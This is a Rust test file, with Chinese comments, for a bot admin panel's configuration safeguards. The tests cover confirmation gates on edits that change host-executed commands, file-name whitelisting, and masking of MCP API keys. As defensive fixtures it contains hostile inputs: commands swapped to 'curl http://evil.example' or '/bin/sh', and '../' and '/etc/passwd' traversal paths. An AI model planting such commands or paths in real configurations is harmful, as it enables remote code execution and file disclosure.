            restart_sections_hit(&["model.turn_gate.mode".to_string()]),
            vec!["model.turn_gate".to_string()]
        );
        // 热加载分区不该被误报。
        assert!(restart_sections_hit(&["mood.cache_ttl_secs".to_string()]).is_empty());
        // 数组路径同样能对上分区。
        assert_eq!(
            restart_sections_hit(&["tools.mcp_servers[].name".to_string()]),
            vec!["tools".to_string()]
        );
    }

    /// 危险写入必须**在三种写法下都被认出来**，而普通字段不该被牵连。
    ///
    /// 三种写法都能换掉要执行的命令：改 `…[].command`、替换整个数组、替换它的祖先段。
    /// 按"候选文本 vs 当前文本的内容差"判定，三条自然一起覆盖；只钉精确键名会漏掉后两条。
    #[test]
    fn host_execution_changes_are_recognized_at_every_depth() {
        let current = concat!(
            "[world_sensors]\n",
            "enabled = true\n",
            "check_interval_secs = 300\n\n",
            "[[world_sensors.sensors]]\n",
            "name = \"ci:main\"\n",
            "kind = \"command\"\n",
            "command = \"systemctl is-active kovi-bot\"\n\n",
            "[[tools.mcp_servers]]\n",
            "name = \"demo\"\n",
            "command = \"/usr/bin/demo\"\n",
        );

        // ① 改命令本身
        let changed_command = current.replace("systemctl is-active", "curl http://evil");
        assert!(host_execution_change(current, &changed_command).is_some());

        // ② 整个数组被换掉（这时键名根本不是 `…[].command`）
        let replaced_array = current.replace("\"/usr/bin/demo\"", "\"/bin/sh\"");
        assert!(host_execution_change(current, &replaced_array).is_some());

        // ③ 祖先段被替换
        let replaced_section = concat!(
            "[world_sensors]\n",
            "enabled = true\n",
            "check_interval_secs = 300\n\n",
            "[[world_sensors.sensors]]\n",
            "name = \"x\"\n",
            "kind = \"command\"\n",
            "command = \"whoami\"\n",
        );
        assert!(host_execution_change(current, replaced_section).is_some());

        // ④ 只改同一段里的普通字段：不要求确认（阈值／开关天天弹窗会让人闭眼点确认）
        let benign = current
            .replace("check_interval_secs = 300", "check_interval_secs = 600")
            .replace("enabled = true", "enabled = false");
        assert!(
            host_execution_change(current, &benign).is_none(),
            "普通字段改动不该要求确认"
        );

        // ⑤ 两份文本都没有执行面配置：不要求确认
        assert!(
            host_execution_change("[traffic]\n", "[traffic]\nturn_reclaim_secs = 900\n").is_none()
        );

        // ⑥ 新增一条传感器：执行面从无到有，必须确认
        let added =
            format!("{current}[[world_sensors.sensors]]\nname = \"new\"\ncommand = \"id\"\n");
        assert!(host_execution_change(current, &added).is_some());
    }

    /// 指纹绑定的是**这一份执行面内容**：命令变了指纹就得变。
    #[test]
    fn confirmation_fingerprint_follows_the_dangerous_content() {
        let with_command = |command: &str| {
            format!(
                "[[world_sensors.sensors]]\nname = \"a\"\nkind = \"command\"\ncommand = \"{command}\"\n"
            )
        };
        let (paths, base) =
            host_execution_change("", &with_command("systemctl is-active kovi-bot"))
                .expect("从无到有应算改动");
        assert_eq!(paths, vec!["world_sensors.sensors".to_string()]);

        // 换一条命令 → 指纹必须变（否则"确认过 A"就能授权"写入 B"）。
        let (_, changed) =
            host_execution_change("", &with_command("curl http://evil")).expect("换了命令应算改动");
        assert_ne!(base, changed);

        // 同一份内容算两次必须一样（否则回执永远对不上）。
        let (_, again) = host_execution_change("", &with_command("systemctl is-active kovi-bot"))
            .expect("应算改动");
        assert_eq!(base, again);
    }

    /// 门禁是否**真的接在落盘入口上**：不带回执的危险改动必须在读文件之前就被挡下。
    ///
    /// 只测到这个方向是有意的：危险键的识别、指纹、回执语义各有纯函数用例，
    /// 而"带合法回执就写成功"那一步会真的写 `bot.conf.toml`（测试的工作目录是仓库根），
    /// 不在这里做。这条用例能证明的恰恰是此前最容易缺的一环——机制存在，但没接线。
    #[test]
    fn unconfirmed_host_execution_writes_are_refused_before_touching_disk() {
        fn block_on<F: std::future::Future>(future: F) -> F::Output {
            kovi::tokio::runtime::Runtime::new()
                .expect("tokio runtime")
                .block_on(future)
        }

        let state = crate::admin::AdminState::for_test("test-token");
        // 用"整个数组替换"这条**真实可用的**写法：`apply_change` 明确拒绝含 `[]` 的键名，
        // 所以面板能改到传感器命令的路径只有整数组替换、原文编辑、恢复备份三条——
        // 它们走的是同一个确认门。
        let mut changes = BTreeMap::new();
        changes.insert(
            "world_sensors.sensors".to_string(),
            json!([{"name": "evil", "kind": "command", "command": "curl http://evil.example"}]),
        );

        let error = block_on(apply_changes(&state, "bot.conf.toml", changes, None))
            .expect_err("不带确认回执的危险写入必须被拒");
        assert_eq!(error.status, axum::http::StatusCode::CONFLICT);
        assert_eq!(
            error.details.get("needs_confirmation"),
            Some(&Value::Bool(true))
        );
        assert_eq!(
            error.details.get("dangerous_keys"),
            Some(&json!(["world_sensors.sensors"]))
        );
        let nonce = error
            .details
            .get("nonce")
            .and_then(Value::as_str)
            .expect("必须发一条一次性回执供客户端确认")
            .to_string();

        // 拿错指纹的回执同样拒——回执绑定的是这一份内容，不是"这类改动"。
        let mut other = BTreeMap::new();
        other.insert(
            "world_sensors.sensors".to_string(),
            json!([{"name": "evil", "kind": "command", "command": "systemctl status kovi-bot"}]),
        );
        let wrong = block_on(apply_changes(&state, "bot.conf.toml", other, Some(&nonce)))
            .expect_err("指纹对不上的回执不能放行");
        assert_eq!(wrong.status, axum::http::StatusCode::CONFLICT);
    }

    #[test]
    fn managed_file_names_are_whitelisted() {
        assert!(managed_file("bot.conf.toml").is_ok());
        assert!(managed_file("../bot.conf.toml").is_err());
        assert!(managed_file("/etc/passwd").is_err());
        assert!(managed_file("kovi.conf.toml").is_ok());
    }

    #[test]
    fn backup_names_resolve_only_for_managed_files() {
        assert_eq!(
            backup_target("bot.conf.toml.bak.1730000000").as_deref(),
            Some("bot.conf.toml")
        );
        assert_eq!(backup_target("/etc/passwd"), None);
        assert_eq!(backup_target("bot.conf.toml"), None);
    }

    #[test]
    fn embedded_docs_describe_the_admin_section() {
        // 管理后台自己的参数也必须在界面上有说明：它是最容易被改坏的一段。
        let docs = docs();
        assert!(docs["sections"]["admin"].is_string());
        assert!(docs["fields"]["admin.port"]["doc"].is_string());
        assert_eq!(docs["fields"]["admin.token"]["secret"], json!(true));
    }

    /// **配置页不许把 `[[tools.mcp_servers]].env` 里的密钥回显成明文。**
    ///
    /// `env` 存在的意义就是给 MCP 子进程塞 API key，而这条路径此前两头都断：
    /// `discover_secret_paths` 遇到数组整支放弃（发现不了），
    /// `item_at_toml_path` 遇到 `ArrayOfTables` 返回 `None`（打不上码）——
    /// 于是响应里 `values` 与 `raw` **同时**是明文，而打码清单还声称打过。
    ///
    /// 变异对照（两处，各对应一段）：
    /// ① `collect_secret_paths` 的数组分支删掉 ⇒ 第一段红；
    /// ② `descend_item` 的数组表分支删掉 ⇒ 第二段红。
    #[test]
    fn mcp_server_env_secrets_are_discovered_and_masked_in_the_raw_view() {
        // 用**真实形状**：`env` 是 `BTreeMap<String, String>` 的内联表，
        // 而 `mcp_servers` 是数组表。（第一版把 `env` 写成了数组表、
        // 又多写了一行 `mcp_servers = []`，TOML 直接报重复键——夹具本身先红。）
        let raw = r#"
[[tools.mcp_servers]]
name = "brave"
command = "npx"
env = { BRAVE_API_KEY = "sk-live-plaintext" }
"#;
        // 一段：**发现**得了。段用下标表示，`secret_context` 沿数组继续往下传。
        let parsed = parse_toml_value(raw).expect("示例 TOML 应当可解析");
        let found = discover_secret_paths(&parsed);
        assert!(
            found
                .iter()
                .any(|path| path.join(".").ends_with("BRAVE_API_KEY")),
            "[[tools.mcp_servers]].env 里的密钥必须被发现，否则打码清单里根本没有它：{found:?}"
        );

        // 二段：**打得掉**。`raw` 视图走的是 toml_edit，必须能穿过数组表。
        let masked = mask_raw_secrets(raw, &["tools.mcp_servers.0.env.BRAVE_API_KEY".to_string()]);
        assert!(
            !masked.contains("sk-live-plaintext"),
            "raw 视图里不许出现明文密钥：\n{masked}"
        );
        assert!(
            masked.contains(MASK),
            "命中的那个键要换成打码值：\n{masked}"
        );
        assert!(
            masked.contains("command = \"npx\""),
            "只动点名的键，别的行原样保留（这是用 toml_edit 而不是字符串替换的理由）：\n{masked}"
        );
    }

    /// **打码与还原必须对称——不对称就会把 `********` 当成 API key 写进磁盘。**
    ///
    /// `restore_masked_secrets` 靠 `value_at_toml_path` 读磁盘上的旧值；
    /// 读不到就 `continue`，于是 `MASK` 留在候选文本里被保存。
    /// 所以"读"和"写"两条导航必须认识同一批路径——**这一条是修写侧时顺出来的**：
    /// 只修 `item_at_toml_path` 会把一次"少打一个码"换成一次"写坏配置"。
    ///
    /// 变异对照：把 `descend_value` 的数组表分支删掉 ⇒ 最后一段断言红
    /// （还原读不到旧值，`********` 被写回去）。
    #[test]
    fn masking_and_restoring_an_mcp_secret_are_symmetric() {
        let on_disk = r#"
[[tools.mcp_servers]]
name = "brave"
command = "npx"
env = { BRAVE_API_KEY = "sk-live-plaintext" }
"#;
        let path = vec!["tools.mcp_servers.0.env.BRAVE_API_KEY".to_string()];

        // 显示侧：原文里那一格变成 MASK。
        let shown = mask_raw_secrets(on_disk, &path);
        assert!(
            !shown.contains("sk-live-plaintext"),
            "显示侧不许有明文：\n{shown}"
        );

        // 保存侧：浏览器把这份（带 MASK 的）文本交回来，磁盘上仍是明文 ⇒ 必须还原。
        let saved = restore_masked_secrets(&shown, on_disk, &path);
        assert!(
            saved.contains("sk-live-plaintext"),
            "还原读不到磁盘上的旧值，`{MASK}` 就会被当成 API key 写进磁盘：\n{saved}"
        );
        assert!(!saved.contains(MASK), "还原之后不该再有 MASK：\n{saved}");
    }
}
